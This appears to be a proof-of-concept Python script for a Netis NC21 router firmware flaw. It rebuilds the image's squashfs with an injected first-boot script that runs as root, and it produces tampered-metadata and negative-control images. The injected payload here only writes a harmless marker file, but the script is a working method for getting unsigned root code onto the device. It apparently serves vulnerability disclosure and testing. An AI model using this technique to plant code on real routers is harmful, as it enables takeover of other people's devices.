#!/usr/bin/env python3
"""Build attacker-crafted firmware images for the Netis NC21 (B08-29) PoC (host side, stdlib + mksquashfs).

Layout of the vendor image (verified with verify_layout.py):
  [0x0:0x40)        U-Boot legacy uImage header (covers the LZMA kernel only)
  [0x40:0x29991B)   LZMA kernel
  [0x29991B:...)    squashfs (le, v4.0, xz, bytes_used from superblock)
  0xFF padding up to 0xA40000
  [0xA40000:end)    fwtool metadata block (deADC0DE + JSON) + vendor trailer (168 bytes)

crafted_full.bin : kernel + a REBUILT squashfs with an injected uci-defaults script + original metadata block
tampered_meta.bin: original image with the metadata JSON edited (version string, same length)
wrong_device.bin : original image with "nc21" -> "nc99" in the metadata JSON (negative control)
no_metadata.bin  : original image truncated at 0xA40000 (negative control)
"""
import hashlib, os, shutil, struct, subprocess, sys

fw, rootfs_src, out_dir, mksquashfs = sys.argv[1:5]
data = open(fw, "rb").read()
sq_off = data.find(b"hsqs")
bytes_used = struct.unpack("<Q", data[sq_off + 40:sq_off + 48])[0]
sq_end = sq_off + bytes_used
meta_start = 0xA40000
assert data[meta_start:meta_start + 4] == b"\xde\xad\xc0\xde", "metadata magic not at 0xA40000"
assert all(b == 0xFF for b in data[sq_end:meta_start]), "padding between squashfs and metadata is not 0xFF"
head = data[:sq_off]                      # uImage header + kernel
meta = data[meta_start:]                  # metadata block + vendor trailer
os.makedirs(out_dir, exist_ok=True)
print("vendor image : size=%d sha256=%s" % (len(data), hashlib.sha256(data).hexdigest()))
print("kernel head  : %d bytes (uImage hdr 64 + LZMA kernel)" % len(head))
print("squashfs     : offset=%d size=%d" % (sq_off, bytes_used))
print("metadata+trailer: offset=0x%x size=%d  %r" % (meta_start, len(meta), meta[:150]))


def write(name, blob, note):
    p = os.path.join(out_dir, name)
    open(p, "wb").write(blob)
    print("%-18s size=%d sha256=%s  %s" % (name, len(blob), hashlib.sha256(blob).hexdigest(), note))
    return p


# 1) rebuilt squashfs with injected first-boot script (runs as root through /etc/init.d/boot -> uci_apply_defaults)
work = os.path.join(out_dir, "craft_rootfs")
if os.path.exists(work):
    shutil.rmtree(work)
shutil.copytree(rootfs_src, work, symlinks=True)
poc = os.path.join(work, "etc", "uci-defaults", "99-cve-poc-marker")
open(poc, "w").write(
    "#!/bin/sh\n"
    "# CVE PoC marker injected into the squashfs by the attacker. uci-defaults scripts are\n"
    "# sourced by root during first boot of the new firmware (/etc/init.d/boot: uci_apply_defaults).\n"
    "echo \"CVE-POC attacker code ran as uid=$(id -u) on $(uname -n) at $(date)\" >> /etc/cve_poc_marker\n"
    "exit 0\n")
os.chmod(poc, 0o755)
new_sq = os.path.join(out_dir, "crafted_rootfs.squashfs")
if os.path.exists(new_sq):
    os.remove(new_sq)
cmd = [mksquashfs, work, new_sq, "-comp", "xz", "-b", "262144", "-no-xattrs", "-all-root",
       "-noappend", "-no-recovery", "-no-exports", "-no-progress"]
r = subprocess.run(cmd, capture_output=True, text=True)
print("mksquashfs rc=%d %s" % (r.returncode, (r.stdout + r.stderr).strip().splitlines()[-1:]))
assert r.returncode == 0 and os.path.exists(new_sq)
sq = open(new_sq, "rb").read()
img = head + sq
pad = (-len(img)) % 0x10000
if len(img) + pad < meta_start:
    pad = meta_start - len(img)
img += b"\xFF" * pad
meta_off = len(img)
img += meta
write("crafted_full.bin", img, "kernel + REBUILT squashfs (injected etc/uci-defaults/99-cve-poc-marker) at 0x%x (%d bytes) + metadata at 0x%x" % (sq_off, len(sq), meta_off))
print("crafted squashfs differs from vendor squashfs: %s" % (hashlib.sha256(sq).hexdigest() != hashlib.sha256(data[sq_off:sq_end]).hexdigest()))

# 2) metadata edits (same length so the file size stays identical)
m = data.find(b'"supported_devices":["nc21"]', meta_start)
assert m > 0
t = bytearray(data)
t[m:m + len(b'"supported_devices":["nc21"]')] = b'"supported_devices":["nc99"]'
write("wrong_device.bin", bytes(t), "metadata JSON edited: nc21 -> nc99 (negative control)")
v = data.find(b'"version": "17.01-SNAPSHOT"', meta_start)
assert v > 0
t = bytearray(data)
t[v:v + len(b'"version": "17.01-SNAPSHOT"')] = b'"version": "99.99-XXXXXXXX"'
write("tampered_meta.bin", bytes(t), "metadata JSON edited: version 17.01-SNAPSHOT -> 99.99-XXXXXXXX (same length)")
write("no_metadata.bin", data[:meta_start], "truncated at 0xA40000: no metadata block (negative control)")
shutil.rmtree(work)
